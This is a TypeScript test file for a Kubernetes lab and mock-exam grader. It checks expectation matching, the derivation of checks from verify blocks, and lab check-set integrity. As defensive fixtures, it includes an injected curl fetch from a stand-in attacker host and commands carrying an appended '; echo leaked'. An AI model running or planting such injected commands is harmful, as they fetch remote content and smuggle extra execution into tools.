/**
 * Grader tests.
 *
 * The engine, the registry and the derivation fallback are all exercised with a
 * fake `ClusterClient`, so no live cluster is needed. Authored checks are also
 * sanity-checked structurally (unique ids, they are the reviewed sets).
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';

import { commandOf, describeExpectation, evaluateCheck, evaluateExpectation, gradeCheckSet, runSingleCheck } from '../src/grader/engine.ts';
import { AUTHORED_CHECK_SETS, AUTHORED_EXERCISE_NUMBERS } from '../src/grader/checks.ts';
import { AUTHORED_EXAM_CHECK_SETS, authoredExamCheckSet } from '../src/grader/exam-checks.ts';
import { examTaskChecks } from '../src/grader/exam-task-checks.ts';
import { authoredCheckSet, checkSetFor, deriveChecks, labTaskChecks, normalizeActionableChecks, normalizeVerificationChecks } from '../src/grader/registry.ts';
import { loadContent } from '../src/content.ts';
import { examShellBootstrap } from '../src/examEnv.ts';
import type { Check, CheckSet, ClusterClient, CommandResult } from '../src/grader/types.ts';

// ---------------------------------------------------------------------------
// Fake cluster client
// ---------------------------------------------------------------------------

interface FakeClient extends ClusterClient {
  /** Every command the grader ran, in order (`kubectl …` or the script). */
  calls: string[];
}

function fakeClient(
  table: Record<string, CommandResult | string>,
  fallback: CommandResult = { code: 127, stdout: '', stderr: 'command not found' },
): FakeClient {
  const calls: string[] = [];
  const lookup = (key: string): CommandResult => {
    const hit = table[key];
    if (hit === undefined) return fallback;
    return typeof hit === 'string' ? { code: 0, stdout: hit, stderr: '' } : hit;
  };
  return {
    calls,
    async kubectl(args) {
      const key = `kubectl ${args.join(' ')}`;
      calls.push(key);
      return lookup(key);
    },
    async shell(script) {
      calls.push(script);
      return lookup(script.trim());
    },
  };
}

// ---------------------------------------------------------------------------
// Expectation evaluation
// ---------------------------------------------------------------------------

test('evaluateExpectation handles every expectation kind', () => {
  const ok: CommandResult = { code: 0, stdout: 'hello world', stderr: '' };
  const bad: CommandResult = { code: 1, stdout: '', stderr: 'boom' };

  assert.equal(evaluateExpectation({ kind: 'exit-zero' }, ok), true);
  assert.equal(evaluateExpectation({ kind: 'exit-zero' }, bad), false);
  assert.equal(evaluateExpectation({ kind: 'exit-nonzero' }, bad), true);
  assert.equal(evaluateExpectation({ kind: 'exit-nonzero' }, ok), false);

  assert.equal(evaluateExpectation({ kind: 'contains', value: 'hello' }, ok), true);
  assert.equal(evaluateExpectation({ kind: 'contains', value: 'HELLO' }, ok), false);
  assert.equal(evaluateExpectation({ kind: 'contains', value: 'HELLO', ignoreCase: true }, ok), true);
  // stderr is folded into the haystack.
  assert.equal(evaluateExpectation({ kind: 'contains', value: 'boom' }, bad), true);

  assert.equal(evaluateExpectation({ kind: 'not-contains', value: 'hello' }, ok), false);
  assert.equal(evaluateExpectation({ kind: 'not-contains', value: 'nope' }, ok), true);

  assert.equal(evaluateExpectation({ kind: 'matches', pattern: '^hello' }, ok), true);
  assert.equal(evaluateExpectation({ kind: 'matches', pattern: '^HELLO', flags: 'i' }, ok), true);
  assert.equal(evaluateExpectation({ kind: 'matches', pattern: '^nope' }, ok), false);

  assert.equal(evaluateExpectation({ kind: 'equals', value: 'hello world' }, ok), true);
  assert.equal(evaluateExpectation({ kind: 'equals', value: '  hello world \n' }, ok), true);
  assert.equal(
    evaluateExpectation({ kind: 'equals', value: 'hello world', trim: false }, { code: 0, stdout: ' hello world ', stderr: '' }),
    false,
  );
});

test('evaluateExpectation preserves one stdout newline without stderr', () => {
  assert.equal(
    evaluateExpectation(
      { kind: 'matches', pattern: '^/etc/kubernetes/manifests\\n?$' },
      { code: 0, stdout: '/etc/kubernetes/manifests\n', stderr: '' },
    ),
    true,
  );
});

test('evaluateExpectation separates stdout and stderr when both are present', () => {
  assert.equal(
    evaluateExpectation(
      { kind: 'matches', pattern: '^result\\nwarning$' },
      { code: 0, stdout: 'result', stderr: 'warning' },
    ),
    true,
  );
});

test('evaluateCheck requires expectedExitCode for every expectation kind', () => {
  const cases: Array<[Check['expect'], string, number]> = [
    [{ kind: 'not-contains', value: 'forbidden' }, '', 0],
    [{ kind: 'contains', value: 'ready' }, 'ready', 0],
    [{ kind: 'matches', pattern: '^ready$' }, 'ready', 0],
    [{ kind: 'equals', value: 'ready' }, 'ready', 0],
    [{ kind: 'exit-zero' }, '', 0],
    [{ kind: 'exit-nonzero' }, '', 7],
  ];
  for (const [expect, stdout, expectedExitCode] of cases) {
    const check: Check = { id: expect.kind, title: expect.kind, args: ['get', 'pods'], expect, expectedExitCode };
    assert.equal(evaluateCheck(check, { code: expectedExitCode === 0 ? 1 : 0, stdout, stderr: '' }), false, `${expect.kind} rejects wrong exit`);
    assert.equal(evaluateCheck(check, { code: expectedExitCode, stdout, stderr: '' }), true, `${expect.kind} accepts matching exit/output`);
  }
});

test('describeExpectation is human readable', () => {
  assert.equal(describeExpectation({ kind: 'exit-zero' }), 'command succeeds (exit 0)');
  assert.match(describeExpectation({ kind: 'contains', value: 'yes' }), /contains "yes"/);
  assert.match(describeExpectation({ kind: 'matches', pattern: '^a', flags: 'i' }), /\/\^a\/i/);
});

// ---------------------------------------------------------------------------
// commandOf
// ---------------------------------------------------------------------------

test('commandOf renders kubectl args and picks the first real script line', () => {
  assert.equal(commandOf({ id: 'a', title: 'a', args: ['get', 'pods'], expect: { kind: 'exit-zero' } }), 'kubectl get pods');
  assert.equal(
    commandOf({
      id: 'b',
      title: 'b',
      args: [],
      script: '# a comment\n\nkubectl get ns',
      expect: { kind: 'exit-zero' },
    }),
    'kubectl get ns',
  );
});

// ---------------------------------------------------------------------------
// gradeCheckSet
// ---------------------------------------------------------------------------

test('gradeCheckSet scores by normalized weight and records every result', async () => {
  const set: CheckSet = {
    exerciseNumber: 99,
    source: 'authored',
    checks: [
      { id: 'pass', title: 'passes', args: ['get', 'ns', 'ok'], expect: { kind: 'exit-zero' }, weight: 2 },
      { id: 'fail', title: 'fails', args: ['get', 'ns', 'missing'], expect: { kind: 'exit-zero' }, weight: 1, hint: 'create it' },
    ],
  };
  const client = fakeClient({ 'kubectl get ns ok': 'namespace/ok' });

  const report = await gradeCheckSet(set, client);

  assert.equal(report.exerciseNumber, 99);
  assert.equal(report.source, 'authored');
  assert.equal(report.total, 2);
  assert.equal(report.passed, 1);
  assert.equal(report.score, 67); // 2 of 3 weight
  assert.deepEqual(
    report.results.map((r) => r.passed),
    [true, false],
  );
  const failed = report.results[1]!;
  assert.equal(failed.expected, 'command succeeds (exit 0)');
  assert.equal(failed.hint, 'create it');
  assert.equal(failed.command, 'kubectl get ns missing');
});

test('gradeCheckSet runs script checks through shell and args checks through kubectl', async () => {
  const set: CheckSet = {
    exerciseNumber: 98,
    source: 'derived',
    checks: [
      { id: 's', title: 'script', args: [], script: 'kubectl get nodes', expect: { kind: 'exit-zero' } },
      { id: 'a', title: 'args', args: ['get', 'nodes'], expect: { kind: 'exit-zero' } },
    ],
  };
  const client = fakeClient({ 'kubectl get nodes': 'node-1' });

  const report = await gradeCheckSet(set, client);

  assert.deepEqual(client.calls, ['kubectl get nodes', 'kubectl get nodes']);
  assert.equal(report.score, 100);
});

test('gradeCheckSet preserves passed live verdicts while grading cleanup checks', async () => {
  const calls: string[] = [];
  const report = await gradeCheckSet({ exerciseNumber: 10, source: 'authored', checks: [
    { id: 'live', title: 'live', args: ['get', 'pod'], expect: { kind: 'exit-zero' }, phase: 'live' },
    { id: 'cleanup', title: 'cleanup', args: ['get', 'pod'], expect: { kind: 'exit-zero' }, phase: 'post-cleanup' },
  ] }, {
    async kubectl() { calls.push('kubectl'); return { code: 1, stdout: '', stderr: 'gone' }; },
    async shell() { calls.push('shell'); return { code: 1, stdout: '', stderr: 'gone' }; },
  }, { priorPassed: { live: true } });
  assert.equal(report.results[0]?.passed, true);
  assert.equal(report.results[1]?.passed, false);
  assert.deepEqual(calls, ['kubectl']);
});

test('gradeCheckSet returns 0 for an empty check set', async () => {
  const report = await gradeCheckSet({ exerciseNumber: 1, source: 'derived', checks: [] }, fakeClient({}));
  assert.equal(report.score, 0);
  assert.equal(report.total, 0);
});

// ---------------------------------------------------------------------------
// Registry + derivation
// ---------------------------------------------------------------------------

function exerciseWith(number: number, verifyLines: string[]): { number: number; verifyBlocks: { lang: string; content: string }[] } {
  return { number, verifyBlocks: [{ lang: 'bash', content: verifyLines.join('\n') }] };
}

test('authored sets are returned for reviewed labs only', () => {
  const authored = authoredCheckSet(1);
  assert.ok(authored);
  assert.equal(authored!.source, 'authored');
  assert.equal(authoredCheckSet(2), undefined);
});

test('checkSetFor prefers the authored set', () => {
  const set = checkSetFor(exerciseWith(1, []));
  assert.equal(set.source, 'authored');
  assert.ok(set.checks.length > 0);
});

test('explicit actionable checks normalize into grader checks without promoting evidence', async () => {
  const command = 'kubectl get namespace exercise-01';
  const exercise = { ...exerciseWith(99, []), actionableChecks: [{ id: '99-namespace', title: 'Namespace exists', command, expectedOutput: 'namespace/exercise-01', hint: 'Create the namespace first.', weight: 2 }] };
  const normalized = normalizeActionableChecks(99, exercise.actionableChecks);
  assert.deepEqual(normalized[0]?.args, ['get', 'namespace', 'exercise-01']);
  assert.equal(normalized[0]?.weight, 2);
  const set = checkSetFor(exercise);
  assert.equal(set.checks.length, 1);
  assert.equal(set.checks[0]?.id, '99-namespace');
  const pass = await gradeCheckSet(set, fakeClient({ [command]: 'namespace/exercise-01' }));
  assert.equal(pass.passed, 1);
  const fail = await gradeCheckSet(set, fakeClient({ [command]: { code: 1, stdout: '', stderr: 'NotFound' } }));
  assert.equal(fail.passed, 0);
});

test('actionable checks deduplicate existing authored commands and reject unsafe commands', () => {
  const duplicate = { command: 'kubectl get namespace exercise-01', title: 'Duplicate namespace' };
  const unsafe = { command: 'kubectl get namespace exercise-01; echo leaked', title: 'Unsafe' };
  const arbitrary = { command: 'echo leaked', title: 'Arbitrary shell command' };
  const set = checkSetFor({ number: 1, verifyBlocks: [], actionableChecks: [duplicate, unsafe] });
  assert.equal(set.checks.filter((check) => check.title === 'Duplicate namespace').length, 0);
  assert.equal(normalizeActionableChecks(1, [unsafe]).length, 0);
  assert.equal(normalizeActionableChecks(1, [arbitrary]).length, 0);
});

test('verification command rows are grading source by default and support explicit evidence-only rows', async () => {
  const rows = normalizeVerificationChecks(99, [
    { id: 'verify-ns', title: 'Namespace exists', command: 'kubectl get namespace exercise-01', expectedOutput: 'namespace/exercise-01' },
    { id: 'evidence-only', command: 'kubectl get pods', expectedOutput: 'Running', gradeable: false },
    { id: 'unsafe', command: 'kubectl get pods; echo leaked', expectedOutput: 'Running' },
  ]);
  assert.deepEqual(rows.map((row) => row.id), ['verify-ns']);
  const exercise = { number: 99, verifyBlocks: [], commandValidations: [{ command: 'kubectl get namespace exercise-01', pattern: 'namespace\\/exercise-01' }] };
  const set = checkSetFor(exercise);
  assert.equal(set.checks.length, 1);
  const pass = await gradeCheckSet(set, fakeClient({ 'kubectl get namespace exercise-01': 'namespace/exercise-01' }));
  const fail = await gradeCheckSet(set, fakeClient({}));
  assert.equal(pass.passed, 1);
  assert.equal(fail.passed, 0);
});

test('checkSetFor derives from verify commands for unreviewed labs', () => {
  const set = checkSetFor(exerciseWith(2, ['k get pods -n exercise-02']));
  assert.equal(set.source, 'derived');
  assert.equal(set.checks.length, 1);
  assert.equal(set.checks[0]!.script, 'k get pods -n exercise-02');
  assert.deepEqual(set.checks[0]!.expect, { kind: 'exit-zero' });
});

test('deriveChecks keeps simple commands and drops unsafe or duplicated ones', () => {
  const set = deriveChecks(
    exerciseWith(32, [
      '# EndpointSlices should list two endpoints',
      'k get endpointslices -n exercise-32 -l kubernetes.io/service-name=payments -o wide',
      'k exec netcheck -n exercise-32 -- nslookup payments.exercise-32.svc.cluster.local',
      `BACKEND_IP=$(k get pod backend -n exercise-05 -o jsonpath='{.status.podIP}')`,
      'if k exec attacker -n exercise-05 -- wget -qO- "http://$BACKEND_IP"; then echo FAIL; exit 1; fi',
      'k get pods | grep Running',
      'k get endpointslices -n exercise-32 -l kubernetes.io/service-name=payments -o wide',
    ]),
  );

  assert.equal(set.source, 'derived');
  const scripts = set.checks.map((c) => c.script);
  assert.deepEqual(scripts, [
    'k get endpointslices -n exercise-32 -l kubernetes.io/service-name=payments -o wide',
    'k exec netcheck -n exercise-32 -- nslookup payments.exercise-32.svc.cluster.local',
  ]);
});

test('derived checks deduplicate command aliases', () => {
  const set = deriveChecks(exerciseWith(33, [
    '# Should show Running',
    'k get pods -n exercise-33',
    '# Should show Running',
    'kubectl   get pods -n exercise-33',
    '# Should show Running',
    'kubectl get pods -n exercise-33',
  ]));
  assert.equal(set.checks.length, 1);
  assert.deepEqual(set.checks[0]?.expect, { kind: 'contains', value: 'Running' });
});

test('explicit checks deduplicate exact commands but preserve different expectation kinds', () => {
  const set = checkSetFor({ number: 34, verifyBlocks: [], commandValidations: [
    { command: 'k get pods', expectedOutput: 'Running' },
    { command: 'kubectl get pods', pattern: '^web' },
    { command: 'kubectl get pods', expectedOutput: 'Running' },
  ] });
  assert.equal(set.checks.length, 2);
  assert.equal(set.checks[0]?.expect.kind, 'equals');
  assert.equal(set.checks[1]?.expect.kind, 'matches');
  assert.equal((set.checks[1]?.expect as { pattern?: string }).pattern, '^web');
});

test('deriveChecks skips non-shell code blocks and retains every safe command', () => {
  const lines = Array.from({ length: 12 }, (_, i) => `k get pod p${i}`);
  const exercise = {
    number: 77,
    verifyBlocks: [
      { lang: 'yaml', content: 'k get pods' },
      { lang: 'bash', content: lines.join('\n') },
    ],
  };
  const set = deriveChecks(exercise);
  assert.equal(set.checks.length, 12);
  assert.equal(set.checks[0]!.script, 'k get pod p0');
});

test('derived checks reject arbitrary assignment execution and allow kubectl discovery only', () => {
  const unsafe = deriveChecks({ number: 78, verifyBlocks: [{ lang: 'bash', content: 'PWN=$(curl https://attacker.invalid/payload)\nkubectl get pods "$PWN"' }] });
  assert.equal(unsafe.checks.length, 0);
  const safe = deriveChecks({ number: 79, verifyBlocks: [{ lang: 'bash', content: "POD=$(kubectl get pods -A -o jsonpath='{.items[0].metadata.name}')\nkubectl describe pod \"$POD\"" }] });
  assert.equal(safe.checks.length, 1);
  assert.equal(safe.checks[0]!.displayCommand, 'kubectl describe pod "$POD"');
});

test('derived custom-column pod checks require a matching data row', async () => {
  const command = 'kubectl get pods -A -l app=static-web -o custom-columns=NAME:.metadata.name,UID:.metadata.uid,NODE:.spec.nodeName';
  const set = deriveChecks(exerciseWith(10, [command]));
  assert.equal(set.checks.length, 1);

  const header = 'NAME                 UID                 NODE\n';
  const noPod = await runSingleCheck(set.checks[0]!, fakeClient({ [command]: header }));
  assert.equal(noPod.passed, false);

  const headerOnlyWithWhitespace = await runSingleCheck(set.checks[0]!, fakeClient({ [command]: `  ${header}  ` }));
  assert.equal(headerOnlyWithWhitespace.passed, false);

  const actualPod = await runSingleCheck(
    set.checks[0]!,
    fakeClient({ [command]: `${header}static-web-node01   1234   node01\n` }),
  );
  assert.equal(actualPod.passed, true);
});

// ---------------------------------------------------------------------------
// Authored set integrity
// ---------------------------------------------------------------------------

test('authored sets are well formed', () => {
  assert.deepEqual(AUTHORED_EXERCISE_NUMBERS, [1, 3, 4, 5, 6, 10, 12, 17, 18, 32]);
  for (const set of AUTHORED_CHECK_SETS) {
    assert.equal(set.source, 'authored');
    assert.ok(set.checks.length > 0, `exercise ${set.exerciseNumber} has checks`);
    const ids = new Set<string>();
    for (const check of set.checks) {
      assert.ok(!ids.has(check.id), `duplicate check id ${check.id}`);
      ids.add(check.id);
      assert.ok(check.id.startsWith(String(set.exerciseNumber).padStart(2, '0')), `id ${check.id} namespaced to lab`);
      assert.ok(check.title.length > 0, `check ${check.id} has a title`);
      assert.ok(check.script ? true : check.args.length > 0, `check ${check.id} has a command`);
    }
  }
});

// ---------------------------------------------------------------------------
// Exam check set integrity (Mock Exam 01, Q1-Q15)
// ---------------------------------------------------------------------------

test('authored exam check sets cover Q1-Q15 and are well formed', () => {
  assert.equal(AUTHORED_EXAM_CHECK_SETS.length, 15);
  const numbers = AUTHORED_EXAM_CHECK_SETS.map((set) => set.exerciseNumber);
  assert.deepEqual(numbers, Array.from({ length: 15 }, (_, i) => i + 1));

  for (const set of AUTHORED_EXAM_CHECK_SETS) {
    assert.equal(set.source, 'authored');
    assert.ok(set.checks.length > 0, `question ${set.exerciseNumber} has checks`);
    const ids = new Set<string>();
    for (const check of set.checks) {
      assert.ok(!ids.has(check.id), `duplicate check id ${check.id}`);
      ids.add(check.id);
      assert.ok(
        check.id.startsWith(`q${set.exerciseNumber}-`),
        `id ${check.id} namespaced to question ${set.exerciseNumber}`,
      );
      assert.ok(check.title.length > 0, `check ${check.id} has a title`);
      assert.ok(check.script ? true : check.args.length > 0, `check ${check.id} has a command`);
      assert.ok((check.weight ?? 1) > 0, `check ${check.id} has a positive weight`);
    }
  }
});

test('authoredExamCheckSet resolves only Q1-Q15', () => {
  for (let n = 1; n <= 15; n++) {
    const set = authoredExamCheckSet(n);
    assert.ok(set, `question ${n} resolves`);
    assert.equal(set!.exerciseNumber, n);
  }
  assert.equal(authoredExamCheckSet(0), undefined);
  assert.equal(authoredExamCheckSet(16), undefined);
  assert.equal(authoredExamCheckSet(999), undefined);
});

// ---------------------------------------------------------------------------
// Per-task checklist (exam + lab)
// ---------------------------------------------------------------------------

test('exam task checks cover Q1-Q15 with non-empty ordered lists', () => {
  for (let n = 1; n <= 15; n++) {
    const tasks = examTaskChecks(n);
    assert.ok(tasks, `question ${n} has task checks`);
    assert.ok(tasks!.length > 0, `question ${n} has at least one task`);
    for (const task of tasks!) {
      assert.ok(task.title.length > 0, `question ${n} task has a title`);
      assert.ok(task.check.title.length > 0, `question ${n} check has a title`);
      assert.ok(task.check.script ? true : task.check.args.length > 0, `question ${n} check has a command`);
      assert.ok(task.check.expect, `question ${n} check has an expectation`);
    }
  }
  assert.equal(examTaskChecks(0), undefined);
  assert.equal(examTaskChecks(16), undefined);
});

test('Q1 task checks follow the fix order', () => {
  // The 15→1 mapping: every question's rows mirror its authored check set.
  for (let n = 15; n >= 1; n--) {
    const authored = authoredExamCheckSet(n)!;
    const tasks = examTaskChecks(n)!;
    assert.deepEqual(
      tasks.map((task) => task.check.id),
      authored.checks.map((check) => check.id),
      `question ${n} rows mirror the authored set`,
    );
  }

  assert.deepEqual(
    examTaskChecks(1)!.map((task) => task.check.id),
    ['q1-configmap', 'q1-configmap-key', 'q1-deployment-volume-mount', 'q1-deployment-volume', 'q1-pod-running'],
  );
});

test('labTaskChecks maps a lab\u2019s check set to rows in order', () => {
  const exercise = { number: 1, verifyBlocks: [] };
  const set = checkSetFor(exercise);
  const rows = labTaskChecks(exercise);
  assert.deepEqual(rows.map((row) => row.check.id), set.checks.map((check) => check.id));
  assert.deepEqual(rows.map((row) => row.title), set.checks.map((check) => check.title));
});

test('every approved lab exposes at least one actionable checklist row', () => {
  const exercises = loadContent().exercises;
  const empty = exercises.filter((exercise) => labTaskChecks(exercise).length === 0).map((exercise) => exercise.number);
  assert.deepEqual(empty, []);
  assert.equal(labTaskChecks(exercises.find((exercise) => exercise.number === 10)!).length, 6);
  assert.equal(labTaskChecks(exercises.find((exercise) => exercise.number === 17)!).length, 1);
  const lab18Rows = labTaskChecks(exercises.find((exercise) => exercise.number === 18)!);
  assert.equal(lab18Rows.length, 2);
  assert.deepEqual(lab18Rows.map((row) => row.check.id), ['18-overlay-module', '18-br-netfilter-module']);
  assert.deepEqual(lab18Rows.map((row) => row.check.script), ['lsmod | grep overlay', 'lsmod | grep br_netfilter']);
});

test('Lab 10 has one authored actionable check for each task instruction', () => {
  const set = authoredCheckSet(10);
  assert.ok(set);
  assert.equal(set!.source, 'authored');
  assert.deepEqual(set!.checks.map((check) => check.id), [
    '10-static-path',
    '10-ready-image-port',
    '10-uid-node',
    '10-delete-recreate',
    '10-manifest-removed',
    '10-mirror-absent',
  ]);
  assert.ok(set!.checks.every((check) => check.script), 'Lab 10 checks must use bounded shell scripts');
  assert.match(set!.checks[0]!.script!, /staticPodPath/);
  assert.match(set!.checks[1]!.script!, /nginx:1\.27/);
  assert.match(set!.checks[1]!.script!, /containerPort|80/);
  assert.match(set!.checks[2]!.script!, /metadata\.uid|UID/);
  assert.match(set!.checks[2]!.script!, /spec\.nodeName|NODE/);
  assert.match(set!.checks[3]!.script!, /kubectl delete pod/);
  assert.match(set!.checks[3]!.script!, /sleep/);
  assert.match(set!.checks[4]!.script!, /static-web\.yaml/);
  assert.match(set!.checks[4]!.script!, /-e/);
  assert.match(set!.checks[5]!.script!, /static-web-/);
  assert.match(set!.checks[5]!.script!, /-z/);
  assert.match(set!.checks[5]!.script!, /sleep/);
});

test('Lab 10 actionable checks validate both passing evidence and failed state', async () => {
  const set = authoredCheckSet(10)!;
  const passingOutput = [
    '/etc/kubernetes/manifests',
    '',
    'POD_UID=pod-uid NODE=control-plane',
    'replacement POD_UID=new-pod-uid',
    '',
    '',
  ];
  for (const [index, check] of set.checks.entries()) {
    const script = check.script!;
    const pass = await runSingleCheck(check, fakeClient({ [script]: { code: 0, stdout: passingOutput[index]!, stderr: '' } }));
    assert.equal(pass.passed, true, `Lab 10 check ${check.id} should accept its evidence`);
    const fail = await runSingleCheck(check, fakeClient({ [script]: { code: 1, stdout: '', stderr: 'invalid evidence' } }));
    assert.equal(fail.passed, false, `Lab 10 check ${check.id} should reject failed execution`);
  }
});

test('Lab 10 remote checks parse through the generated shell bootstrap', () => {
  const set = authoredCheckSet(10)!;
  const byId = new Map(set.checks.map((check) => [check.id, check]));
  const bootstrap = examShellBootstrap({ clusterName: 'cka-test', kubeconfig: '/tmp/k', kubectlBinary: 'kubectl' });
  const parse = (id: string) => {
    const script = byId.get(id)!.script!;
    return spawnSync('bash', ['-n', '-c', `${bootstrap}\n${script}`], { encoding: 'utf8' });
  };

  for (const id of ['10-static-path', '10-manifest-removed']) {
    const result = parse(id);
    assert.equal(result.status, 0, `${id} must parse: ${result.stderr}`);
    assert.match(byId.get(id)!.script!, /ssh control-plane \"/);
    assert.match(byId.get(id)!.script!, /\\\$\(awk/);
    assert.match(byId.get(id)!.script!, /\\\$path/);
  }

  for (const id of ['10-ready-image-port', '10-uid-node', '10-delete-recreate', '10-mirror-absent']) {
    const result = parse(id);
    assert.equal(result.status, 0, `${id} must remain parseable: ${result.stderr}`);
    assert.doesNotMatch(byId.get(id)!.script!, /ssh control-plane/);
  }
});

test('Lab 10 path checks accept command output with one trailing newline', async () => {
  const set = authoredCheckSet(10)!;
  const pathCheck = set.checks.find((check) => check.id === '10-static-path')!;
  const removedCheck = set.checks.find((check) => check.id === '10-manifest-removed')!;
  const pathResult = await runSingleCheck(
    pathCheck,
    fakeClient({ [pathCheck.script!]: { code: 0, stdout: '/etc/kubernetes/manifests\n', stderr: '' } }),
  );
  assert.equal(pathResult.passed, true);
  const removedResult = await runSingleCheck(
    removedCheck,
    fakeClient({ [removedCheck.script!]: { code: 0, stdout: '', stderr: '' } }),
  );
  assert.equal(removedResult.passed, true);
});

test('runSingleCheck reports pass and fail against a fake client', async () => {
  const check: Check = { id: 'c', title: 'c', args: ['get', 'ns', 'ok'], expect: { kind: 'exit-zero' } };

  const pass = await runSingleCheck(check, fakeClient({ 'kubectl get ns ok': 'namespace/ok' }));
  assert.equal(pass.passed, true);
  assert.equal(pass.command, 'kubectl get ns ok');
  assert.equal(pass.expected, 'command succeeds (exit 0)');

  const fail = await runSingleCheck(check, fakeClient({}));
  assert.equal(fail.passed, false);
  assert.equal(fail.command, 'kubectl get ns ok');

  const scriptCheck: Check = { id: 's', title: 's', args: [], script: 'kubectl get nodes', expect: { kind: 'exit-zero' } };
  const client = fakeClient({ 'kubectl get nodes': 'node-1' });
  const scriptVerdict = await runSingleCheck(scriptCheck, client);
  assert.equal(scriptVerdict.passed, true);
  assert.deepEqual(client.calls, ['kubectl get nodes']);
});
